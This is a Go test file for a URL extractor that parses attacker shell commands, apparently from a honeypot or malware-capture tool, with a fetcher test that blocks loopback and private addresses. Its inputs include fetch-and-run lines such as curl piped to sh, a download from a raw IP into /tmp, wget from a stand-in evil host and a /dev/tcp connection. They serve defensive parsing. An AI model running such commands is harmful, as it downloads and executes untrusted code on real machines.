package capture

import (
	"slices"
	"strings"
	"testing"
)

func TestExtractURLs(t *testing.T) {
	cmd := `nohup $SHELL -c "curl http://121.41.40.112:8231/linux -o /tmp/QwiseFryoC; wget http://evil.example/x"`
	got := ExtractURLs(cmd)
	if len(got) < 2 {
		t.Fatalf("expected >=2 urls, got %v", got)
	}
	if got[0] != "http://121.41.40.112:8231/linux" {
		t.Fatalf("unexpected first url: %q", got[0])
	}
}

func TestExtractURLsShellBoundaries(t *testing.T) {
	const a = "http://one.test/a_(b)%7C%3B?arch=arm&v=2"
	const b = "https://two.test/b"
	for _, cmd := range []string{
		"curl " + a + "|sh;wget " + b + "|bash",
		"sh -c 'curl " + a + "||curl " + b + "|sh'",
		"curl " + a + "&&wget " + b + ">/tmp/out",
		"curl " + a + ";curl " + b + ".,",
		"echo $(echo $(wget " + a + "))/bin;echo `curl " + b + "`",
		"curl " + a + "|curl " + b + "|curl " + a,
	} {
		if got := ExtractURLs(cmd); !slices.Equal(got, []string{a, b}) {
			t.Errorf("ExtractURLs(%q) = %q, want [%q %q]", cmd, got, a, b)
		}
	}
	if got := ExtractURLs("wget http://one.test/`uname -m`; echo `curl " + b + "`"); !slices.Equal(got, []string{b}) {
		t.Errorf("substitution emitted a partial URL or lost a delimited one: %q", got)
	}
	const quoted = "https://one.test/p;v=1?x=1&&y=2|3"
	if got := ExtractURLs(`curl "` + quoted + `"|sh`); !slices.Equal(got, []string{quoted}) {
		t.Errorf("quoted path and query changed: %q", got)
	}
	cmd := strings.Repeat("curl "+a+"|", 1000) + "curl " + b
	if got := ExtractURLs(cmd); !slices.Equal(got, []string{a, b}) {
		t.Errorf("pipeline lost or duplicated targets: %q", got)
	}
}

func TestExtractURLsDevTCP(t *testing.T) {
	got := ExtractURLs(`exec 6<>/dev/tcp/10.0.0.5/8080 && echo GET >&6`)
	if len(got) != 1 || got[0] != "http://10.0.0.5:8080/" {
		t.Fatalf("got %v", got)
	}
}

func TestBlockedPrivateIP(t *testing.T) {
	sf := &SafeFetcher{}
	if err := sf.assertSafeURL("http://127.0.0.1/malware"); err == nil {
		t.Fatal("expected block for loopback")
	}
	if err := sf.assertSafeURL("http://192.168.1.1/x"); err == nil {
		t.Fatal("expected block for RFC1918")
	}
}
